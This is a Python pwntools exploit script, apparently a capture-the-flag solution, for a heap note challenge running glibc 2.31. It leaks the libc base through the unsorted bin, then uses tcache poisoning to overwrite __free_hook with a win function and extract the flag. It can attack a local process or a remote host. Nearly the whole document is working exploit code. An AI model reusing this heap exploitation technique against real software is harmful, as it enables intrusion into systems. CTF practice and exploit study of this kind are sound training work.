#!/usr/bin/env python3
import os, sys
from pwn import *

HERE = os.path.dirname(os.path.abspath(__file__))
exe = ELF(HERE + '/files/chall', checksec=False)
libc = ELF(HERE + '/files/libc.so.6', checksec=False)
context.binary = exe
context.log_level = 'info'

WIN = 0x4012b6
UNSORTED_OFF = 0x1ecbe0  # &main_arena+0x60 dans ce libc 2.31

def start():
    if args.REMOTE:
        return remote(sys.argv[1], int(sys.argv[2]))
    d = HERE + '/files'
    return process([d + '/chall'], cwd=d, env={'FLAG': 'NCTF{REDACTED}'})

def alloc(io, idx, size):
    io.sendlineafter(b'> ', b'1')
    io.sendlineafter(b'index', str(idx).encode())
    io.sendlineafter(b'size', str(size).encode())

def free(io, idx):
    io.sendlineafter(b'> ', b'2')
    io.sendlineafter(b'index', str(idx).encode())

def edit(io, idx, data):
    io.sendlineafter(b'> ', b'3')
    io.sendlineafter(b'index', str(idx).encode())
    io.send(data)

def view(io, idx):
    io.sendlineafter(b'> ', b'4')
    io.sendlineafter(b'index', str(idx).encode())
    io.recvuntil(b'note %d: ' % idx)
    return u64(io.recvn(6).ljust(8, b'\x00'))

io = start()

# 1) fuite libc via unsorted bin
alloc(io, 0, 0x500)
alloc(io, 1, 0x20)
free(io, 0)
leak = view(io, 0)
libc.address = leak - UNSORTED_OFF
log.info('libc base = %#x', libc.address)
assert libc.address & 0xfff == 0

# 2) tcache poisoning -> __free_hook = win
free_hook = libc.sym['__free_hook']
alloc(io, 2, 0x20)
alloc(io, 3, 0x20)
free(io, 2)
free(io, 3)
edit(io, 3, p64(free_hook).ljust(0x20, b'\x00'))
alloc(io, 4, 0x20)
alloc(io, 5, 0x20)
edit(io, 5, p64(WIN).ljust(0x20, b'\x00'))
free(io, 1)  # declenche win()

data = io.recvall(timeout=5)
print(data.decode(errors='replace'))
import re
m = re.search(rb'NCTF\{[^}]*\}', data)
if m:
    log.success('FLAG: %s', m.group().decode())
